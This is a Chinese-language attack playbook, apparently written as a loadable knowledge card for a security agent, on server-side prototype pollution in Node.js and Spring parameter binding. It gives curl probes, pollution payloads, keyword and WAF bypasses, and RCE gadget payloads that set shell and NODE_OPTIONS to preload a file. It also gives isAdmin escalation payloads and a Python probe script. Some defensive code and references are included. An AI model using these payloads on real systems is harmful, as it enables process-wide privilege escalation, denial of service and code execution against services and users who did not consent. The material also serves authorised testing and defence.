---
title: 服务端原型链污染：从入口到 RCE
categories: ["web"]
topics: ["原型链污染", "Node.js", "参数绑定", "Gadget 链"]
signals: ["__proto__", "constructor.prototype", "prototype pollution", "lodash.merge", "Object.prototype"]
load_when: 目标接受 JSON/查询串并做深合并、递归赋值，需要判断能否污染 Object.prototype 并升级到 RCE 时
---

# 服务端原型链污染：从入口到 RCE

> **适用版本**：Node.js 生态（Express/koa/Fastify + qs/lodash/自研深合并）为主；Java 部分只覆盖参数绑定与属性注入，语义与 JS 原型链不同，需分别对待。
> **最后更新**：2026-12-05
> **覆盖**：`__proto__` 与 `constructor.prototype` 入口、qs/body-parser/lodash 行为、Spring 参数绑定、污染到 RCE 的 gadget、黑盒检测与白盒审计。
> **参考**：PortSwigger 原型链污染专题、OWASP、qs 与 lodash 仓库、ppmap，见文末。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage
第一信号：接口接受 `application/json` 或 `x-www-form-urlencoded`，且参数名是嵌套结构（`a[b][c]=1`、`{"a":{"b":1}}`），同时服务端有明显"合并、默认值、配置覆盖"的语义。这类地方一旦递归赋值到 `__proto__`，污染是**进程级**的：一次请求污染，后续所有请求（含其他用户）都受影响。

五分钟命令清单：

```bash
# 1) 探测查询串解析器是否支持深层结构
curl -s -o /dev/null -w '%{http_code}\n' 'https://t/?a[b][c]=1'
# 2) 两种入口各打一发（注意 URL 编码）
curl -s -o /dev/null -w '%{http_code}\n' 'https://t/?__proto__[pp]=1'
curl -s -o /dev/null -w '%{http_code}\n' 'https://t/?constructor[prototype][pp]=1'
# 3) JSON 深合并入口
curl -s -X POST 'https://t/api/settings' -H 'Content-Type: application/json' \
  -d '{"__proto__":{"isAdmin":true},"theme":"dark"}'
# 4) 用"回显型"标记判断是否污染成功（污染后新对象自带该键）
curl -s 'https://t/api/me' | grep -o 'pp":1' | head -1
# 5) 本地复现该库的行为，别靠猜
node -e 'const m=require("lodash/merge");const o={};m(o,JSON.parse("{\"__proto__\":{\"x\":1}}"));console.log(({}).x)'
```

| 现象 | 推断 |
| --- | --- |
| `?a[b][c]=1` 被解析成嵌套对象 | 用的是 qs 类解析器，具备污染基础 |
| 响应里出现自己没传过的字段 | 污染已生效，且对象被序列化带出 |
| 污染后立即 500 | 污染了 `toString`/`length` 等敏感键，属 DoS 级证据 |
| 只有 `?__proto__[x]=1` 无效但 `constructor[prototype]` 有效 | 存在 `__proto__` 关键字黑名单，用构造器绕 |
| 后续独立请求也异常 | 进程级污染已确认，影响面远超当前用户 |
| JSON body 污染无效 | `JSON.parse` 只建自有属性，除非应用做了递归合并 |
| Spring 端点忽略 `class` 参数 | 高版本 JDK/框架已禁用 `class` 属性绑定 |

先做三个基线，避免把"配置项同名"误判成污染：①不传该参数时的响应；②传一个普通键（`pp`）时的响应；③重启后是否恢复（污染本来就不落盘）。

## 核心知识点

### 1. 入口形态：只有"递归赋值"才会污染
`__proto__` 出现在对象字面量或 `JSON.parse` 结果里时，只是**一个自有属性**，不会改原型：

```js
JSON.parse('{"__proto__":{"x":1}}')      // 只有自有属性 __proto__，{} .x 仍是 undefined
merge({}, JSON.parse('{"__proto__":{"x":1}}'))  // 递归赋值 -> ({}).x === 1
```

危险写法：

```js
function deepMerge(target, source) {
  for (const k in source) {                    // for...in 会遍历原型链
    if (typeof source[k] === 'object') {
      target[k] = target[k] || {};
      deepMerge(target[k], source[k]);         // target["__proto__"] 就是 Object.prototype
    } else {
      target[k] = source[k];
    }
  }
  return target;
}
```

- 只要 `k === "__proto__"` 且目标对象是普通对象，`target[k]` 取到的就是 `Object.prototype`，随后写入即全局污染。
- `constructor.prototype` 是同一件事的另一个入口：`target["constructor"]` 是 `Object` 函数，`.prototype` 又是 `Object.prototype`。

### 2. qs / body-parser / Express 的行为差异
- `express.urlencoded({ extended: true })` 用 qs，支持 `a[b][c]=1` 的深层结构；`extended: false` 用 `querystring`，不产生嵌套。
- qs 对 `__proto__` 与 `constructor` 有专门防护，但行为随版本与 `allowPrototypes`、`plainObjects` 选项变化；是否可利用需按目标版本实测。
- 关键不是"框架是否安全"，而是"业务层拿到解析结果后又做了一次合并/默认值填充"——二次合并才是最常见的污染点。

```js
const merged = Object.assign({}, defaults, qs.parse(req.query));  // 浅合并通常安全
const merged2 = deepMerge({}, qs.parse(req.query));               // 深合并危险
```

### 3. lodash 与常见 merge 库
- `_.merge`、`_.mergeWith`、`_.defaultsDeep`、`_.set`、`_.zipObjectDeep` 在历史版本可污染 `Object.prototype`；具体受影响版本以 `npm audit` 与官方 changelog 为准（需实测，不凭记忆断言版本号）。
- `_.set({}, '__proto__.x', 1)` 可直接污染，即使没有用户输入拼接：审计时这类调用同样危险。
- 其他库（deepmerge 类、hoek、json8-merge-patch 等）历史上都有过类似问题，需按 lockfile 逐个核对。
- 防御对照：解析结果用 `Object.create(null)` 承载、合并前 `Object.hasOwn` 过滤 `__proto__`/`constructor`/`prototype`、启动时 `Object.freeze(Object.prototype)`（会破坏依赖库，慎用）。

```js
// 安全写法：显式丢弃危险键
const UNSAFE = new Set(['__proto__', 'constructor', 'prototype']);
const safeMerge = (t, s) => {
  for (const k of Object.keys(s)) {
    if (UNSAFE.has(k)) continue;
    if (isPlainObject(s[k])) safeMerge(t[k] ??= {}, s[k]);
    else t[k] = s[k];
  }
  return t;
};
```

### 4. Java / Spring 参数绑定
- Spring MVC 的 `WebDataBinder` 支持嵌套属性绑定：`?user.name=x`、`?user.address.city=y`，也能触达对象内的任意可写属性。
- `class` 属性在历史版本可被绑定（`?class.module.classLoader...`），后续版本默认禁止对 `Class` 类型赋值（需实测目标 JDK/框架版本）。
- 若容器是 Tomcat 且应用目录可写，存在"通过绑定改写日志 Valve 的 pattern 落盘 webshell"的公开链，但强依赖版本与部署细节（需实测），不要默认它一定成立。
- Java 里没有 JS 的原型链语义，这里的本质是**属性注入**；`@InitBinder` 的 `setAllowedFields`/`setDisallowedFields` 才是主要防线。

```java
@InitBinder
public void initBinder(WebDataBinder binder) {
    binder.setDisallowedFields("class.*", "*.class.*", "classLoader*");
    binder.setAllowedFields("user.name", "user.email");   // 白名单优先
}
```

### 5. 从污染到 RCE 的 gadget 链（Node）
污染本身只是"能写一个全局属性"，要 RCE 必须找到把属性当**配置**用的 sink：

- `child_process` 选项污染：`spawn`/`execFile` 的 `shell`、`argv0`、`env` 会被对象合并补全，污染 `Object.prototype.shell = 'node'` 或 `env.NODE_OPTIONS` 可改变执行语义（需实测 Node 版本）。
- `NODE_OPTIONS` 注入：污染 `env` 后让子进程带上 `--require /proc/self/environ`，把可控环境变量变成预加载模块。
- 模板引擎：EJS 的 `settings['view options']`、Pug 的 `pretty`/`compileDebug`、Handlebars 的 `helpers`，污染后影响 `res.render` 的编译路径。
- 通用对象合并型配置：`axios`、`got`、`request` 的 options 被深合并时，可注入 `proxy`、`headers`，做 SSRF 或凭据外带。
- 权限判断：`if (user.isAdmin)`、`if (config.debug)`、`if (opts.force)` 这类读原型的判断，是最常见的"免 RCE 直接越权"路径。

```js
// 污染标记 -> 越权
{"constructor":{"prototype":{"isAdmin":true}}}
// 污染标记 -> 影响子进程（需目标代码真的调 child_process）
{"__proto__":{"shell":"/bin/sh","env":{"NODE_OPTIONS":"--require /tmp/x.js"}}}
```

### 6. 检测与确认
- 黑盒：用"可观测标记"（如 `{"__proto__":{"pp":"1"}}`），再找一个会把任意对象序列化返回的端点看是否带出 `pp`。
- 更可靠的是行为标记：污染 `status`、`isAdmin`、`debug` 等业务布尔值，观察权限或响应变化。
- 白盒：搜 `merge(`、`defaultsDeep`、`Object.assign` 深拷贝实现、`for (const k in`、`JSON.parse` 后的递归、`_.set(`。
- 注意污染是进程级：如果目标多实例/多进程（cluster、pm2），需要每个 worker 都打一遍才稳定命中。

## 攻击链与解题流程

### Step 1 确认解析器与可控入口
**目的**：找到"用户输入 → 嵌套对象"的通道。
**命令**：
```bash
curl -s 'https://t/api/x' -H 'Content-Type: application/json' -d '{"a":{"b":1}}'
curl -s -o /dev/null -w '%{http_code}\n' 'https://t/api/x?a[b][c]=1'
```
**前提**：有可回显的端点（回显错误信息、回显配置、回显用户资料）。
**失败分支**：查询串被完全忽略 → 只走 JSON body；两者都不解析嵌套 → 找 GraphQL/表单/上传的元数据字段。

### Step 2 建立可观测标记
**目的**：把"污染成功"变成可重复观察的信号。
**命令**：
```bash
curl -s -X POST 'https://t/api/settings' -H 'Content-Type: application/json' \
  -d '{"__proto__":{"pp_marker":"1"}}'
curl -s 'https://t/api/me' | grep -c 'pp_marker'
```
**前提**：服务端存在深合并；标记键不与业务字段冲突。
**失败分支**：回显端点不序列化原型属性 → 改用 `Object.keys`/`for...in` 影响到的输出（如模板变量循环、错误页 dump）。

### Step 3 绕过关键字过滤
**目的**：`__proto__` 被拦时仍能触达原型。
**命令**：依次试 `constructor[prototype]`、`constructor.prototype`、`__pro__proto__to__`、`["__proto__"]`（JSON 数组下标形态）、URL 编码 `%5f%5fproto%5f%5f`。
**前提**：过滤发生在字符串层面而非递归逻辑里。
**失败分支**：服务端用 `Object.create(null)` 或白名单键 → 该入口彻底不可用，换入口。

### Step 4 定位 sink 并构造 gadget
**目的**：把"能写全局属性"变成越权或命令执行。
**命令**：以 `isAdmin`、`debug`、`shell`、`env`、`view options` 为关键词审计依赖与模板调用。
**前提**：知道框架与主要依赖（`package.json` 泄露、错误栈、`/package-lock.json` 可读）。
**失败分支**：找不到读原型的 sink → 退回越权/DoS 影响，或转向客户端原型链污染。

### Step 5 验证影响面与持久性
**目的**：确认污染跨请求、跨用户生效，并评估是否可 RCE。
**命令**：换一个干净 session、不带 payload 重放同一接口；观察是否仍带污染特征。
**前提**：目标为单进程或已污染全部 worker。
**失败分支**：重启即恢复、或每个请求独立进程（serverless）→ 只能在单次请求生命周期内利用，改打"单请求内 gadget"。

## 常见变体与绕过
- `constructor[prototype][x]=1`：绕过只黑名单 `__proto__` 的实现。
- 数组下标形态：`a[0][__proto__][x]=1`、`{"a":[{"__proto__":{"x":1}}]}`。
- 键名变形：`__pro__proto__to__`、`__proto__ `（尾部空格）、大小写 `__PROTO__`（取决于实现是否大小写敏感）。
- 编码层绕过：WAF 只解一层 URL 编码，`%255f%255fproto%255f%255f` 二次解码后生效。
- `Object.prototype` 上的 getter：`__defineGetter__` 在少数实现里可写入（需实测）。
- 污染 `toString`/`valueOf`/`length`：直接 DoS，是"污染成功"的强证据。
- 污染 `json spaces`：影响 Express `JSON.stringify` 输出格式，可作为无声标记。
- 与权限判断组合：污染 `isAdmin`、`role`、`scopes`，比 RCE 更快出结果。
- GraphQL 深合并：变量里的嵌套 input 被合并到默认参数上。
- 客户端→服务端：先污染浏览器端（客户端 PP）再借助服务端渲染（SSR）把污染值带回 Node 进程。

## 工具与脚本模板
### 依赖与版本
| 组件 | 用途 | 版本/获取 |
| --- | --- | --- |
| node | 本地复现合并行为 | 与目标主版本一致更佳（需实测） |
| npm / pnpm | 查依赖与 lockfile | 系统自带 |
| curl | 黑盒探测 | 系统自带 |
| Burp Suite | 手工改包与对比响应 | 版本需实测 |
| ppmap | 批量探测 PP 入口 | https://github.com/kleiton0x00/ppmap |
| Semgrep | 审计 `merge`/`_.set` 调用点 | `pip install semgrep` |

### 命令：本地对照实验
```bash
mkdir -p pp && cd pp && npm init -y >/dev/null
npm i lodash qs express >/dev/null 2>&1
node -e '
const _ = require("lodash");
const qs = require("qs");
const a = {}; _.merge(a, JSON.parse("{\"__proto__\":{\"pp\":1}}"));
console.log("lodash.merge ->", ({}).pp);
const b = JSON.parse(qs.parse("").constructor ? "{}" : "{}");
const c = qs.parse("a[__proto__][pp2]=1");
console.log("qs keys ->", JSON.stringify(c));
console.log("after qs ->", ({}).pp2);
'
```

### 脚本模板：黑盒探测 + 标记回读
```python
#!/usr/bin/env python3
# pp_probe.py —— 依次尝试多种入口形态，并用回显端点确认是否污染
import json, sys, urllib.parse
import requests

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'https://target'
S = requests.Session()
PAYLOADS = [
    ('GET', '/?__proto__[pp_marker]=1', None),
    ('GET', '/?constructor[prototype][pp_marker]=1', None),
    ('GET', '/?' + urllib.parse.quote('__proto__') + '[pp_marker]=1', None),
    ('POST', '/api/settings', {'__proto__': {'pp_marker': '1'}}),
    ('POST', '/api/settings', {'constructor': {'prototype': {'pp_marker': '1'}}}),
]
for method, path, body in PAYLOADS:
    try:
        r = S.request(method, BASE + path, json=body, timeout=10)
        hit = 'pp_marker' in r.text
        print(f'{method:4} {path:48} {r.status_code} marker={hit}')
    except Exception as exc:
        print(f'{method:4} {path:48} ERR {exc}')
print('--- 回读 ---')
print(S.get(BASE + '/api/me', timeout=10).text[:400])
```

## 易错点与验证
| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 `JSON.parse` 能污染 | body 传了 `__proto__` 却毫无变化 | 本地跑 `({}).x`，确认需要递归合并才生效 |
| 用 `obj.hasOwnProperty` 判断 | 明明污染了却返回 false | 改判 `({}).marker !== undefined` |
| 只在当前请求内观察 | 找不到 sink 就放弃 | 用一个全新 session 重放，看污染是否跨请求 |
| 把同名业务配置当污染 | 响应里有 `debug:true` 但来自配置 | 换一个从不出现的键名做标记 |
| 忽略多 worker | 命中率像"随机成功" | 连续打 N 次（N≥进程数），或找共享状态入口 |
| `__proto__` 被 WAF 拦就收手 | 一直 403 | 换 `constructor[prototype]`、编码、数组下标形态 |
| Spring 里照搬 JS payload | 参数被忽略 | 检查是否高版本 JDK 已禁 `class` 绑定（需实测） |
| 污染 `toString` 后进程崩 | 后续请求全 500 | 这本身就是证据，但会打断测试，慎用 |

## 进阶方向
- 依赖供应链：`npm audit`、lockfile diff、私有 registry 投毒，寻找"合并型"工具库。
- 单请求内 gadget：serverless 环境下污染活不过一次请求，需找同一请求内立即读取的 sink。
- SSR 场景：客户端 PP 与服务端渲染共享对象图时，可把浏览器侧污染带进 Node。
- 与其他原语组合：污染 → 配置改写 → SSRF/模板注入；污染 → 凭据读取 → 横向。
- Java 侧继续深入：`WebDataBinder` 白名单缺失、`ClassLoader` 属性链、表达式注入（SpEL/OGNL）与参数绑定的接续。
- 防御视角：入口用 `Object.create(null)`、键名白名单、`Object.freeze(Object.prototype)`、CI 中加 SAST 规则拦 `_.merge(userInput)`。

## 参考来源
1. PortSwigger: Prototype Pollution — https://portswigger.net/web-security/prototype-pollution（访问于 2026-12-05）
2. OWASP: Prototype Pollution — https://owasp.org/www-community/vulnerabilities/Prototype_Pollution（访问于 2026-12-05）
3. lodash Releases（变更与安全修复） — https://github.com/lodash/lodash/releases（访问于 2026-12-05）
4. qs（查询串解析器的防护选项） — https://github.com/ljharb/qs（访问于 2026-12-05）
5. BlackFan: client-side-prototype-pollution — https://github.com/BlackFan/client-side-prototype-pollution（访问于 2026-12-05）
6. ppmap: 原型链污染扫描器 — https://github.com/kleiton0x00/ppmap（访问于 2026-12-05）
7. Node.js Security Best Practices — https://nodejs.org/en/learn/getting-started/security-best-practices（访问于 2026-12-05）
8. Spring Framework Reference（数据绑定章节） — https://docs.spring.io/spring-framework/reference/（访问于 2026-12-05）
9. HackTricks: Node.js Prototype Pollution — https://book.hacktricks.wiki/en/pentesting-web/deserialization/nodejs-proto-prototype-pollution/index.html（访问于 2026-12-05）
